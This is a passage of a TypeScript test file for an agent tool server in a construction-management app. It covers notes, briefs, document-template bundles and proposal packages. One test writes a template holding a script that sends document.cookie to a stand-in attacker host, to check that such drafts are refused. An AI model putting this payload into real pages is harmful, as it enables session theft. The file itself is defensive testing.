  const onInvoice = await call(c, 'add_note', { about: [{ collection: 'invoices', id: 'inv-j12-2' }], kind: 'email', body: 'Maya asked for the invoice to be split by floor.', source: { kind: 'email', ref: 'msg-456' } });
  const invAbout = (onInvoice.data?.note as Shaped)?.about;
  check(has(invAbout, 'invoices', 'inv-j12-2') && has(invAbout, 'jobs', 'j12') && has(invAbout, 'accounts', 'c1'), 'add_note on an invoice is also linked to its job and customer');
  const again = await call(c, 'add_note', { about: [j12, { collection: 'people', id: 'p1' }], kind: 'note', body: 'Hall oak floor: Maya would rather refinish it than replace it.', toldBy: 'Jon Harper' });
  check((again.data?.similar as Shaped[] | undefined)?.some((n) => n.id === toldNote.id), 'add_note returns a similar earlier entry');

  // update_about: the version read, at most 1,200 characters, and the entries it drew on
  const v = (await call(c, 'brief', { about: j12 })).data.about.version as number;
  const elsewhere = await call(c, 'add_note', { about: [{collection:'jobs', id:'j2'}], kind:'call', body:'Unrelated job', toldBy:'Owner' });
  check((await call(c, 'update_about', {about:j12,body:'Unrelated job',version:v,from:[elsewhere.data.note.id]})).error.includes('on this record'), 'About cannot cite another job’s log as evidence');
  const from = [toldNote.id];
  const saved = await call(c, 'update_about', { about: j12, body: 'Whole-house remodel for the Harpers.\n- Hall oak floor: refinish, not replace.', version: v, from });
  check(saved.data?.about.version === v + 1 && saved.data.about.updatedBy === `${dana.name}'s agent` && saved.data.about.byAgent, "update_about saves the next version, by Dana Cole's agent");
  check((await call(c, 'update_about', { about: j12, body: 'Older text.', version: v, from })).error.includes('changed after it was read'), 'update_about with a stale version is refused');
  check((await call(c, 'update_about', { about: j12, body: 'x'.repeat(1201), version: v + 1, from })).error.includes('1,200'), 'update_about with 1,201 characters is refused');
  check((await call(c, 'update_about', { about: j12, body: 'x'.repeat(1200), version: v + 1, from: [] })).error.includes('drawn from'), 'update_about without entries to draw from is refused');
  check((await call(c, 'update_about', { about: j12, body: 'Short.', version: v + 1 })).error !== '', 'update_about with no from at all is refused');
  check((await call(c, 'update_about', { about: j12, body: 'Short.', version: v + 1, from: ['n-nope'] })).error.includes('n-nope'), 'update_about from an entry that does not exist is refused');
  check((await call(c, 'update_about', { about: { collection: 'invoices', id: 'inv-j12-2' }, body: 'Short.', version: 0, from })).error.includes("don't take an About"), 'an invoice takes no About');

  // brief: About, log, open decisions and money, from core
  const proposed = await call(c, 'add_note', { about: [j12], kind: 'decision', body: 'Maya is leaning toward a matte finish on the floor.', toldBy: 'Maya Harper', decision: { status: 'proposed' } });
  const compact = (await call(c, 'brief', { about: j12, contextOnly: true })).data;
  check(compact.context.summary.startsWith('Whole-house') && !compact.money && !compact.record.address, 'linked context includes About without unrelated job fields or financial totals');
  check(compact.context.openDecisions.some((n: Shaped) => n.id === proposed.data.note.id) && compact.context.notes.some((n: Shaped) => n.id === onInvoice.data.note.id), 'linked context separates proposals from dated document notes');
  const brief = (await call(c, 'brief', { about: j12 })).data;
  const billing = (await call(c, 'job_billing', { jobId: 'j12' })).data;
  const costs = (await call(c, 'job_costs', { jobId: 'j12' })).data.totals;
  check(brief.record.id === 'j12' && brief.record.label === jobName && brief.about.version === v + 1 && brief.about.body.startsWith('Whole-house'), 'brief: the job and its About, with the version');
  const expected = logOf(st.db, j12);
  check(JSON.stringify(brief.log.map((e: Shaped) => e.id)) === JSON.stringify(expected.slice(0, 20).map((e) => (e.type === 'note' ? e.note.id : e.activity.id))) && brief.log.some((e: Shaped) => e.type === 'activity') && (brief.olderEntries ?? 0) === Math.max(0, expected.length - 20), `brief: the job's Log, notes and document events, newest first, at most 20 (${brief.log.length})`);
  check((brief.openDecisions as Shaped[]).map((d) => d.id).join() === proposed.data.note.id, 'brief: open decisions are the proposed ones');
  const m = brief.money;
  check(['contract', 'billed', 'received', 'outstanding', 'overdue', 'drafts', 'leftToBill'].every((k) => m.billing[k] === billing[k]), 'brief: billing figures equal what job_billing reports');
  check(m.costs.budget === costs.budget && m.costs.committed === costs.committed && m.costs.actual === costs.actual && m.costs.paidOut === costs.paid && m.bills && m.budgets.contract.price === costs.contractPrice, 'brief: cost totals equal job_costs, with bills and budgets');
  check(Array.isArray(brief.parties) && brief.parties.length > 0 && brief.parties.some((p: { role?: string }) => Boolean(p.role)), 'brief: includes linked job parties with roles and contact details');
  check(Array.isArray(brief.projects) && Array.isArray(brief.openTasks), 'brief: includes active projects and open tasks when Tasks plugin is on');
  check(Array.isArray(brief.bidPackages) && brief.bidPackages.some((bp: { bids?: unknown[] }) => Array.isArray(bp.bids) && bp.bids.length > 0), 'brief: includes live bidPackages and per-vendor bids when Bids plugin is on');
  const customer = (await call(c, 'brief', { about: { collection: 'accounts', id: 'c1' } })).data;
  check(customer.about.version === 0 && customer.jobs.some((j: { jobId: string }) => j.jobId === 'j12') && !customer.money, 'brief on a company: no About yet (version 0), and the jobs it is on');
  check((await call(c, 'brief', { about: { collection: 'budgetLines', id: st.db.budgetLines[0].id } })).error !== '', 'brief refuses a record that takes no notes');
  console.log(`  brief on a job: ${JSON.stringify(brief).length} characters`);
  const busy: Store = { db: Array.from({ length: 25 }).reduce<Db>((d, _, i) => putNote(d, NOTABLE, { about: [j12], kind: 'note', date: '2026-11-01', author: dana.id, body: `Entry ${i}` }), st.db) };
  const big = (await call(await connect(busy), 'brief', { about: j12 })).data;
  check(big.log.length === 20 && big.olderEntries === logOf(busy.db, j12).length - 20, `brief: at most 20 entries, and how many are older (${big.olderEntries})`);

  // search_notes
  const found = (await call(c, 'search_notes', { about: j12, text: 'OAK floor' })).data.notes as Shaped[];
  check(found.length === 3 && found.every((n) => /oak/i.test(n.body) && /floor/i.test(n.body)) && found[2].id === 'n-j12-1', 'search_notes by record and words, any case, newest first');
  const decisions = (await call(c, 'search_notes', { about: j12, decisionsOnly: true })).data.notes as Shaped[];
  check(decisions.length >= 3 && decisions.every((n) => n.kind === 'decision' || n.decision), 'search_notes decisions only');
  check((await call(c, 'search_notes', { kind: 'email', since: '2026-11-25', until: '2026-11-25' })).data.notes.every((n: { kind: string; date: string }) => n.kind === 'email' && n.date.startsWith('2026-11-25')), 'search_notes by kind and dates');
  const one = (await call(c, 'search_notes', { limit: 1 })).data;
  check(one.notes.length === 1 && one.more > 0 && (await call(c, 'search_notes', { since: 'soon' })).error !== '', 'search_notes caps its reply and says how many more, and refuses a bad date');

  // history: each write names its tool and says what it did
  const rows = fake.history.filter((h) => ['add_note', 'update_about'].includes(h.context?.tool ?? ''));
  check(rows.some((h) => h.record_id === toldNote.id && h.context?.tool === 'add_note' && h.description === `Logged a call on ${jobName}`), `add_note's history row has the tool and "Logged a call on ${jobName}"`);
  check(rows.some((h) => h.record_id === 'jobs:j12' && h.context?.tool === 'update_about' && h.description === `Updated the About for ${jobName}`), "update_about's history row has the tool and its description");

  check((await call(c, 'set_plugin', { pluginId: 'buildtrack.notes', on: false, confirmed: true })).error.includes('always on'),
    'Notes is required by the platform');
}

// ── A document's log (recordSections): its notes without activity, and its bids' notes on a bid package ──
{
  const { docLogOf, logOf, partsOf } = await import('../src/plugins/notes/timeline');
  const { partyName } = await import('../src/model');
  const db = seed();
  const note = (about: RecordRef[], date: string, body: string): NoteInput => ({ about, kind: 'call', date, author: 'u1', body });
  const ids = (ns: { id: string }[]) => ns.map((n) => n.id).join(' ');

  const inv = { collection: 'invoices', id: 'inv-j8-2' };
  const sent: Activity = { id: 'e-inv-sent', date: '2026-11-27T09:00:00', partyId: 'c6', jobId: 'j8', invoiceId: inv.id, title: '', doc: 'Invoice 8-2', amount: 0, text: 'Sent', color: '' };
  const withNote = putNote(db, NOTABLE, note([inv], '2026-11-26', 'Sam will pay Friday.'));
  const onInv = { ...withNote, activity: [...withNote.activity, sent] };
  const invNote = onInv.notes[onInv.notes.length - 1];
  check(logOf(onInv, inv).some((e) => e.type === 'activity') && ids(docLogOf(onInv, inv)) === `${invNote.id} n-j8-2`, "an invoice's log on its page is its notes, newest first, without its activity events");

  const pkg = { collection: 'bidPackages', id: 'bp-j12-1' };
  const bids = (db as unknown as { bids: { id: string; packageId: string; vendorId: string }[] }).bids.filter((b) => b.packageId === pkg.id);
  check(bids.length >= 2 && ids(partsOf(db, NOTABLE, pkg)) === ids(bids), "a bid package's parts, offered as also about, are its bids");
  const onPkg = putNote(db, NOTABLE, note([pkg], '2026-11-25', 'Scope walk with the electricians.'));
  const onBid = putNote(onPkg, NOTABLE, note([{ collection: 'bids', id: bids[1].id }], '2026-11-26', 'They will hold the price until January.'));
  const [first, second] = docLogOf(onBid, pkg);
  const bidLabel = NOTABLE.find((n) => n.collection === 'bids')!.label!(bids[1], onBid);
  check(docLogOf(onBid, pkg).length === 2 && first.body.startsWith('They will hold') && second.body.startsWith('Scope walk'), "a bid's note shows on its package's log, newest first");
  check(first.about.some((r) => r.collection === 'bids' && r.id === bids[1].id) && bidLabel.includes(partyName(onBid, bids[1].vendorId)), "the bid's note is linked to the bid, named after its vendor");
}

// ── Requests served at the same time each act as their own person, with their own plugins ──
{
  const ctxFor = (user: AgentContext['user'], off: string[]): AgentContext => ({
    db: store.db, plugins: activeOf(PLUGIN_BASES, normalizeChoices({ off, roles: {} })), company: { id: 'c1', name: 'x' }, user,
    save: async () => {}, rpc: async <T,>() => null as T, history: async () => [],
    pdf: async () => { throw new Error('no pdf'); }, templates: async () => { throw new Error('no templates'); },
  });
  const files = (filesAccess: AgentContext['filesAccess']) =>
    offeredTools({...ctxFor(USER, []), filesAccess}).filter(t => t.files).map(t => t.name).sort().join();
  check(!files(undefined) && !files('off'), 'Files tools require explicit access');
  check(files('pilot') === 'find_files,search_company_files' && files('team').includes('organize_file'), 'Pilot tools are read only');
  // a tool that reads the shared rules' answers after waiting, while the other request runs
  const probe = defineTool({
    name: 'probe', title: 'Probe', description: '', input: z.object({ wait: z.number() }),
    run: async (_ctx, { wait }) => {
      await new Promise((r) => setTimeout(r, wait));
      return { who: signedInAccount()?.name, procurement: isOn('buildtrack.procurement') };
    },
  });
  const read = (r: Awaited<ReturnType<typeof runTool>>) => JSON.parse(text(r as { content?: unknown }));
  const keys = defineTool({ name: 'keys', title: 'Keys', description: '', input: z.object({ name: z.string() }), writes: true, run: (_ctx, args) => ({ keys: Object.keys(args) }) });
  check(read(await runTool(ctxFor(USER, []), keys, { name: 'x', reason: 'Because' })).keys.join() === 'name', 'a reason never reaches the tool');
  const [ann, dana] = await Promise.all([
    runTool(ctxFor({ email: 'ann@example.com', name: 'Ann Lee' }, ['buildtrack.procurement']), probe, { wait: 30 }),
    runTool(ctxFor(USER, []), probe, { wait: 1 }),
  ]);
  check(read(ann).who === 'Ann Lee' && read(ann).procurement === false && read(dana).who === 'Dana Cole' && read(dana).procurement === true, 'two requests at once: each sees its own person and plugins, even after an await');
  check(signedInAccount() === null && isOn('buildtrack.bids') === false, 'nothing about a request is left behind after it');
}

// ── Agents edit the document templates (src/plugins/documents/bundle-tools.ts, the PDF function's src/documents/server/bundle.ts) ──
{
  const st = await cloudStore({ ...store.db, plugins: undefined });
  const fake = st.cloud!;
  fake.companies = [{ id: 'c1', name: st.db.companyName, created_at: '2026-11-01' }];
  // the PDF function, run in this process as the agent server asks it: as the signed-in person, on the same database
  const pdfCalls: string[] = [];
  const ask: AskPdf = async (body) => {
    pdfCalls.push(Object.keys(body).join());
    const res = await handlePdfRequest(new Request('http://app.test/api/pdf', { method: 'POST', headers: { authorization: 'Bearer t', 'content-type': 'application/json' }, body: JSON.stringify(body) }),
      { supabaseUrl: 'http://supabase.test', supabaseKey: 'k' }, async () => ({ sb: fake.client, claims: { sub: 'u-dana', email: USER.email, user_metadata: { full_name: USER.name } } }));
    const out = await res.json();
    if (!res.ok) throw new Error(out.error_description);
    return out;
  };
  const c = await connect(st, { ask });
  const offered = (await c.listTools()).tools;
  const BUNDLE_TOOLS = ['list_bundle_files', 'read_bundle_file', 'write_bundle_file', 'preview_bundle', 'activate_bundle', 'reset_bundle', 'delete_bundle_version', 'download_bundle', 'upload_bundle'];
  check(BUNDLE_TOOLS.every((n) => offered.some((t) => t.name === n)), 'agents are offered the document template tools');
  check(offered.filter((t) => ['activate_bundle', 'reset_bundle', 'delete_bundle_version'].includes(t.name)).every((t) => t.annotations?.destructiveHint) && offered.find((t) => t.name === 'preview_bundle')?.annotations?.readOnlyHint, 'activating, going back to Standard and deleting may ask first; previewing is read-only');

  const listed = await call(c, 'list_bundle_files', {});
  check(listed.data?.showing === 'Standard' && listed.data.files.some((f: { path: string }) => f.path === 'theme/style.css') && listed.data.versions.length === st.db.documentBundles.length, `with no version active, list_bundle_files shows Standard's ${listed.data?.files?.length} files and the ${st.db.documentBundles.length} version(s) there are`);
  const css = (await call(c, 'read_bundle_file', { path: 'theme/style.css' })).data?.text as string;
  const guideText = (await call(c, 'read_bundle_file', { path: 'GUIDE.md' })).data?.text as string;
  check(css?.includes('.bd-company') && /## Rules/.test(guideText) && /## Every key/.test(guideText), "read_bundle_file reads Standard's stylesheet, and GUIDE.md is the kit's guide");
  check((await call(c, 'read_bundle_file', { path: '../other-company/x' })).error.includes("isn't a path in the kit"), 'a path that leaves the kit is refused');

  // a draft from Standard with one colour changed: kept, not active
  const first = Math.max(0, ...st.db.documentBundles.map((v) => v.number)) + 1;
  const one = await call(c, 'write_bundle_file', { from: 'standard', path: 'theme/style.css', text: `${css}\n.bd-company { color: rgb(200, 30, 120); }\n`, note: 'Pink name' });
  const v1 = st.db.documentBundles.find((v) => v.number === first);
  check(!one.error && one.data.version === first && one.data.canBeUsed && v1?.note === 'Pink name' && v1.createdBy === st.db.team[0].id && !st.db.documentBundle, `write_bundle_file keeps version ${first} as a draft, made by Dana, and nothing is active (${one.error})`);
  check(fake.history.some((h) => h.description === `Edited theme/style.css in document templates: version ${first}` && h.context?.tool === 'write_bundle_file'), `history says "Edited theme/style.css in document templates: version ${first}", by write_bundle_file`);
  const filesBefore = st.db.bundleFiles.length;

  // activating asks first, naming the version and who made it
  const asked = await call(c, 'activate_bundle', { version: first });
  check(asked.data?.needsConfirmation && new RegExp(`version ${first} \\("Pink name", made by Dana Cole on \\d{4}-\\d{2}-\\d{2}\\)`).test(asked.data.change) && /every PDF/.test(asked.data.change) && !st.db.documentBundle, `activate_bundle asks first: "${asked.data?.change}"`);
  check(!(await call(c, 'activate_bundle', { version: first, confirmed: true })).error && st.db.documentBundle === v1!.id, `confirmed, version ${first} is active`);

  // writing to the active version is refused: a write from it is a new draft, and the active version stays exactly as it was
  const activeFiles = JSON.stringify(st.db.documentBundles.find((v) => v.id === st.db.documentBundle)!.files);
  const two = await call(c, 'write_bundle_file', { path: 'documents/document.mustache', text: (await call(c, 'read_bundle_file', { path: 'documents/document.mustache' })).data.text.replace('<article', '<article data-v2'), note: 'v2' });
  check(!two.error && two.data?.version === first + 1 && st.db.documentBundle === v1!.id && JSON.stringify(st.db.documentBundles.find((v) => v.id === v1!.id)!.files) === activeFiles && st.db.documentBundles.find((v) => v.number === first + 1)?.from === v1!.id,
    `writing to the active version is refused by construction: write_bundle_file from it makes version ${first + 1} (from ${first}), and version ${first} stays active with the same files`);
  check(st.db.bundleFiles.length === filesBefore + 1, 'the new draft adds one file record: the rest are shared with the version it came from');

  // a <script>: kept as a draft with the problem reported, and it can't be activated or previewed
  const script = await call(c, 'write_bundle_file', { from: first + 1, path: 'documents/document.mustache', text: '<article class="budget-doc">{{name}}<script>fetch("https://evil.example/" + document.cookie)</script></article>\n' });
  const n3 = first + 2;
  check(script.data?.version === n3 && script.data.canBeUsed === false && script.data.problems.some((p: string) => /<script>/.test(p) && !p.startsWith('Note')) && st.db.documentBundles.some((v) => v.number === n3), `a write with a <script> is stored as a draft with the problem reported ("${script.data?.problems?.[0]}")`);
  const refusedActivate = await call(c, 'activate_bundle', { version: n3, confirmed: true });
  check(refusedActivate.error.includes(`Version ${n3} can't be used`) && /<script>/.test(refusedActivate.error) && st.db.documentBundle === v1!.id, `and it can't be activated: "${refusedActivate.error.slice(0, 90)}…"`);
  const refusedPreview = await call(c, 'preview_bundle', { version: n3, on: { kind: 'invoice', id: st.db.invoices[0].number } });
  check(refusedPreview.error.includes(`Version ${n3} can't be drawn`), 'nor previewed: the preview says why rather than drawing Standard');
  check((await call(c, 'preview_bundle', { version: first + 1, part: 'layout:proposal', on: { kind: 'invoice', id: st.db.invoices[0].number } })).error.includes("Layouts can't be previewed yet"), 'asked for a layout, the preview says layouts can\'t be previewed yet');
  check((await call(c, 'write_bundle_file', { path: 'samples/invoice/x.json', text: '{}' })).error.includes("isn't part of the templates") && (await call(c, 'write_bundle_file', { path: 'notes.txt', text: 'x' })).error.includes("doesn't use notes.txt"), "the kit's own files and files BuildTrack doesn't use can't be written");

  // deleting: your own draft at once; never the active one; someone else's asks first
  const del = await call(c, 'delete_bundle_version', { version: n3 });
  check(!del.error && del.data?.deleted === n3 && !st.db.documentBundles.some((v) => v.number === n3) && fake.history.some((h) => h.description === `Deleted document templates version ${n3}`), 'delete_bundle_version deletes your own draft without asking');
  check((await call(c, 'delete_bundle_version', { version: first, confirmed: true })).error.includes('is active') && st.db.documentBundles.some((v) => v.number === first), 'the active version is never deleted');
  const theirs = await call(c, 'write_bundle_file', { from: first + 1, path: 'pages/terms.md', text: 'Our terms.\n' });
  const v4 = st.db.documentBundles.find((v) => v.number === theirs.data?.version)!;
  await writeChanges(fake.client, 'c1', diffRecords(st.db as unknown as AnyDb, { ...st.db, documentBundles: st.db.documentBundles.map((v) => (v.id === v4.id ? { ...v, createdBy: st.db.team[1].id } : v)) } as unknown as AnyDb, new Map(), 'test'), { id: 'other', description: 'Made by another member' });
  const askDel = await call(c, 'delete_bundle_version', { version: v4.number });
  check(askDel.data?.needsConfirmation && askDel.data.change.includes(`made by ${st.db.team[1].name}`) && st.db.documentBundles.some((v) => v.id === v4.id), `someone else's version asks first: "${askDel.data?.change}"`);
  await call(c, 'delete_bundle_version', { version: v4.number, confirmed: true });

  // a member: the database refuses the activation, and the tool says the database's reason
  fake.refuse = adminOnly;
  const member = await call(c, 'activate_bundle', { version: first + 1, confirmed: true });
  check(member.error.includes('Only owners and admins') && member.error.includes('row-level security') && st.db.documentBundle === v1!.id, `a member's activate_bundle fails with the database's reason: "${member.error}"`);
  check((await call(c, 'reset_bundle', { confirmed: true })).error.includes('Only owners and admins') && st.db.documentBundle === v1!.id, 'and so does reset_bundle');
  fake.refuse = () => false;

  // download, then upload the same kit by its file in the company's folder: the same version, nothing new kept
  const kit = await call(c, 'download_bundle', { version: first });
  const stored = fake.objects.get(`files/c1/${kit.data?.file}`);
  check(kit.data?.version === first && /^kit-[0-9a-f]{64}\.zip$/.test(kit.data.file) && stored?.contentType === 'application/zip' && new URL(kit.data.url).searchParams.get('download') === kit.data.name, `download_bundle stores version ${first}'s kit as ${kit.data?.file} and links to it`);
  const versionsBefore = st.db.documentBundles.length;
  const again = await call(c, 'upload_bundle', { file: kit.data.file });
  check(again.data?.version === first && again.data.existing === true && st.db.documentBundles.length === versionsBefore, `upload_bundle of that file is version ${first} again: nothing new is kept`);
  const b64 = Buffer.from(stored!.bytes).toString('base64');
  const edited = await call(c, 'upload_bundle', { base64: b64, note: 'Same kit, as base64' });
  check(edited.data?.version === first && edited.data.existing, 'the same zip sent as base64 reads the same');
  check((await call(c, 'upload_bundle', { file: 'c2/kit.zip' })).error.includes("isn't the name of a file") && (await call(c, 'upload_bundle', { file: 'https://evil.example/kit.zip' })).error.includes("isn't the name of a file"), "upload_bundle fetches only a file in this company's folder, by name, never an address");
  const evil = packZip({ 'kit/documents/document.mustache': '<article>{{name}}<script>alert(1)</script></article>\n', 'kit/theme/style.css': 'body {}\n' });
  const refusedUpload = await call(c, 'upload_bundle', { base64: Buffer.from(evil).toString('base64') });
  check(refusedUpload.error.includes("wasn't kept") && /<script>/.test(refusedUpload.error) && st.db.documentBundles.length === versionsBefore, 'an uploaded kit with a <script> is refused as Settings refuses it, and nothing is kept');
  check((await call(c, 'upload_bundle', { base64: 'A'.repeat(3_000_000) })).error.includes('at most 2 MB'), 'a zip over 2 MB sent in the call is refused before it is read');

  // back to Standard
  const reset = await call(c, 'reset_bundle', {});
  check(reset.data?.needsConfirmation && (await call(c, 'reset_bundle', { confirmed: true })).data?.active === 'Standard' && !st.db.documentBundle, 'reset_bundle asks first, then documents use Standard');
  check(pdfCalls.every((k) => k === 'templates' || k === 'preview,as'), 'every piece of template work went to the PDF function as { templates } or { preview }');
}

// ── Agents assemble, edit and mark packages as sent (src/plugins/documents/tools.ts) ───────
{
  type PkgDb = Db & { packages: { id: string; jobId: string; name: string; status: string; sent?: { bundle: string; copies: { to: string; pdf?: StoredFile }[]; snapshot: StoredFile } }[]; packageParts: { id: string; packageId: string; part: Record<string, unknown> }[] };
  // attach one file to the proposal's job so { fileId } can be tested, and one to another job for cross-job refusal
  const proposal = store.db.budgets.find((b) => b.status === 'Draft' && b.kind === 'Proposal')!;
  const otherProposal = store.db.budgets.find((b) => b.jobId !== proposal.jobId && b.kind === 'Proposal')!;
  const otherBill = store.db.bills.find((b) => b.jobId !== proposal.jobId)!;
  const jobFile: StoredFile = { fileId: 'f-spec', name: 'Finish schedule.pdf', type: 'application/pdf', size: 12000, uploaded: '2026-11-25T10:00:00Z' };
  const otherJobFile: StoredFile = { fileId: 'f-other-job', name: 'Other plans.pdf', type: 'application/pdf', size: 9000, uploaded: '2026-11-25T10:00:00Z' };
  const baseWithBill = createBill({ ...store.db, plugins: undefined }, proposal.jobId, otherBill.vendorId, 'bill-pkg-file');
  const withFiles = editBill(editBill(baseWithBill, 'bill-pkg-file', () => ({ attachments: [jobFile] })), otherBill.id, () => ({ attachments: [otherJobFile] }));
  const st = await cloudStore(withFiles);
  const fake = st.cloud!;
  const pdfRequests: Record<string, unknown>[] = [];
  const c = await connect(st);
  const offered = (await c.listTools()).tools;
  const PKG_TOOLS = ['list_layouts', 'list_packages', 'compose', 'add_part', 'move_part', 'remove_part', 'write_page', 'mark_sent'];
  check(PKG_TOOLS.every((n) => offered.some((t) => t.name === n)), 'agents are offered all package tools');
  check(
    offered.filter((t) => ['list_layouts', 'list_packages'].includes(t.name)).every((t) => t.annotations?.readOnlyHint)
    && offered.find((t) => t.name === 'mark_sent')?.annotations?.destructiveHint === true,
    'list_layouts and list_packages are read-only; mark_sent asks first',
  );

  // list_layouts & list_packages
  const layouts = await call(c, 'list_layouts');
  check(layouts.data?.layouts.some((l: { name: string }) => l.name === 'proposal-contract') && layouts.data.layouts.some((l: { name: string }) => l.name === 'change-order-agreement'), 'list_layouts lists Standard package layouts');
  const propLayouts = await call(c, 'list_layouts', { kind: 'proposal' });
  check(propLayouts.data?.layouts.length === 1 && propLayouts.data.layouts[0].name === 'proposal-contract', 'list_layouts filters by document kind');
  check((await call(c, 'list_layouts', { kind: 'letter' })).error.includes('No feature'), 'list_layouts refuses an unknown kind');
  const initialPkgs = await call(c, 'list_packages', { status: 'Draft' });
  check(initialPkgs.data?.packages.some((p: { id: string; link: string }) => p.id === 'pk-j12' && p.link === '/packages/pk-j12'), 'list_packages lists the sample draft package with its preview link');

  // compose: valid package with layout + job file, saved in one change
  const composed = await call(c, 'compose', {
    for: { kind: 'proposal', id: proposal.number },
    layout: 'proposal-contract',
    parts: [{ fileId: jobFile.fileId }],
  });
  const pkgId = composed.data?.id as string;
  check(
    !composed.error && pkgId && composed.data.link === `/packages/${pkgId}` && composed.data.parts.length === 4
    && composed.data.parts[3].part.file?.fileId === jobFile.fileId && Array.isArray(composed.data.warnings),
    `compose creates a draft package from a layout plus a job file (${composed.data?.parts?.length} parts, link ${composed.data?.link}${composed.error ? `, err: ${composed.error}` : ''})`,
  );
  check(fake.history.some((h) => h.record_id === pkgId && h.context?.tool === 'compose' && h.description.startsWith('Created package')), 'compose saves as one history change');

  // compose refuses parts from another job (document or file) without saving anything
  const pkgsBefore = (st.db as PkgDb).packages.length;
  const wrongDoc = await call(c, 'compose', { jobId: proposal.jobId, parts: [{ document: { kind: 'proposal', id: otherProposal.id } }] });
  check(wrongDoc.error.includes('another job') && (st.db as PkgDb).packages.length === pkgsBefore, `compose refuses a document from another job ("${wrongDoc.error}")`);
  const wrongFile = await call(c, 'compose', { jobId: proposal.jobId, parts: [{ fileId: otherJobFile.fileId }] });
  check(wrongFile.error.includes('another job') || wrongFile.error.includes("isn't a file of this job"), `compose refuses a file from another job ("${wrongFile.error}")`);
  check((st.db as PkgDb).packages.length === pkgsBefore, 'refused compose saves nothing');

  // add_part, write_page, move_part, remove_part
  const added = await call(c, 'add_part', { packageId: pkgId, part: { data: 'job_summary' } });
  check(!added.error && added.data?.partId && added.data.position === 5, 'add_part appends a data page and returns its partId');
  check((await call(c, 'add_part', { packageId: pkgId, part: { document: { kind: 'proposal', id: otherProposal.id } } })).error.includes('another job'), 'add_part refuses a document from another job');

  const note = await call(c, 'write_page', { packageId: pkgId, title: 'Personal note', text: '# Hello {{customer.name}}\n\nExcited to build this.', position: 1 });
  check(!note.error && note.data?.partId && note.data.position === 1, 'write_page adds a one-off Markdown page at position 1');

  const moved = await call(c, 'move_part', { partId: added.data.partId, position: 2 });
  check(!moved.error && moved.data?.parts[1]?.id === added.data.partId && moved.data.parts[0]?.id === note.data.partId, 'move_part moves a part to its 1-based position');

  const removed = await call(c, 'remove_part', { partId: added.data.partId });
  check(!removed.error && removed.data?.removed === added.data.partId && !removed.data.parts.some((p: { id: string }) => p.id === added.data.partId), 'remove_part removes the part from the draft');

  // download_pdf forwards layout and packageId cleanly to /api/pdf
  const mockAsk: AskPdf = async (body) => {
    pdfRequests.push(body);
    return { url: 'http://app.test/object/sign/mock', pages: 3, bytes: 1234, sha256: 'abc', name: 'mock.pdf', fileId: 'pdf-abc', warnings: [] };
  };
  const cPdf = await connect(st, { ask: mockAsk });
  const dlLayout = await call(cPdf, 'download_pdf', { kind: 'proposal', document: proposal.number, layout: 'proposal-contract' });
  const dlPkg = await call(cPdf, 'download_pdf', { packageId: pkgId });
  check(!dlLayout.error && pdfRequests[0]?.layout === 'proposal-contract' && (pdfRequests[0]?.document as { id: string })?.id === proposal.id, 'download_pdf with layout forwards { document, layout } to /api/pdf');
  check(!dlPkg.error && Array.isArray(pdfRequests[1]?.parts) && (pdfRequests[1]?.parts as unknown[]).length === 5 && pdfRequests[1]?.name === composed.data.name, 'download_pdf with packageId forwards the draft package parts and name to /api/pdf');

  const byDocument = await call(cPdf, 'download_pdf', { kind: 'proposal', document: proposal.number });
  const { name: _packageName, ...expected } = pdfRequests[1];
  check(!byDocument.error && isDeepStrictEqual(pdfRequests[2], expected),
    'download_pdf by document uses the draft packet parts, numbering and recipient with the Document tab filename');

  // mark_sent: refuses invalid package before asking; asks first without changing anything; confirmed marks sent and moves proposal to Sent
  const emptyPkg = await call(c, 'compose', { jobId: proposal.jobId, name: 'Empty draft', parts: [] });
  check((await call(c, 'mark_sent', { packageId: emptyPkg.data.id })).error.includes('no parts'), 'mark_sent refuses an empty package before asking');
  const askSend = await call(c, 'mark_sent', { packageId: pkgId });
  check(
    askSend.data?.needsConfirmation && askSend.data.change.includes(composed.data.name) && askSend.data.change.includes(`Proposal ${proposal.number}`)
    && st.db.budgets.find((b) => b.id === proposal.id)?.status === 'Draft'
    && (st.db as PkgDb).packages.find((p) => p.id === pkgId)?.status === 'Draft',
    `mark_sent without confirmation asks first (naming the package, recipient and proposal status change) and changes nothing ("${askSend.data?.change}")`,
  );
  const sentRes = await call(c, 'mark_sent', { packageId: pkgId, confirmed: true });
  check(
    !sentRes.error && sentRes.data?.status === 'Sent'
    && st.db.budgets.find((b) => b.id === proposal.id)?.status === 'Sent'
    && (st.db as PkgDb).packages.find((p) => p.id === pkgId)?.status === 'Sent',
    'mark_sent with confirmed: true locks the package and moves the draft proposal to Sent',
  );
  check(fake.history.some((h) => h.record_id === pkgId && h.context?.tool === 'mark_sent' && h.description.startsWith('Sent ')), 'mark_sent records one history change with tool mark_sent');
  check((await call(c, 'add_part', { packageId: pkgId, part: { page: 'terms' } })).error.includes('was sent'), 'a sent package refuses add_part');
  check((await call(c, 'mark_sent', { packageId: pkgId, confirmed: true })).error.includes('was sent'), 'a sent package cannot be marked sent again');
  check((await call(cPdf, 'download_pdf', { packageId: pkgId })).error.includes('already sent'), 'download_pdf refuses a sent package by packageId, pointing to its page');
  const sentList = await call(c, 'list_packages', { jobId: proposal.jobId, status: 'Sent' });
  check(sentList.data?.packages.some((p: { id: string; sent?: { at: string } }) => p.id === pkgId && !!p.sent?.at), 'list_packages filters Sent packages with sent details');

  // A confirmed switch request cannot remove bid documents from a construction workspace.
  const bidPkg = (st.db as unknown as BidsDb).bidPackages[0];
  check((await call(c, 'set_plugin', { pluginId: 'buildtrack.bids', on: false, confirmed: true })).error.includes('always on'),
    'confirmed requests cannot disable Bids');
  check(!(await call(c, 'document_data', { jobId: bidPkg.jobId, document: bidPkg.id })).error, 'bid documents remain available');
}

// ── Vendor standing (Preferred / Do Not Use) ──────────────────────────────────────────────
{
  const { buildAccount, compareVendorsByStanding, isDoNotUseVendor, isPreferredVendor } = await import('../src/contacts');
  const { whyNotInvite } = await import('../src/plugins/bids/bids');
  const st = await cloudStore({ ...store.db, plugins: undefined });
  const fake = st.cloud!;
  const c = await connect(st);

  // Domain helpers & buildAccount transitions
  const pref = buildAccount(st.db, { name: 'Alpha Preferred Co', types: ['Subcontractor'], trade: 'Electrical', vendorStanding: 'Preferred' });
  const dnu = buildAccount(st.db, { name: 'Beta Blocked Co', types: ['Subcontractor'], trade: 'Electrical', vendorStanding: 'Do Not Use' });
  const std = buildAccount(st.db, { name: 'Gamma Standard Co', types: ['Subcontractor'], trade: 'Electrical' });
  check(isPreferredVendor(pref) && !isDoNotUseVendor(pref) && pref.vendorStanding === 'Preferred', 'buildAccount sets vendorStanding: Preferred');
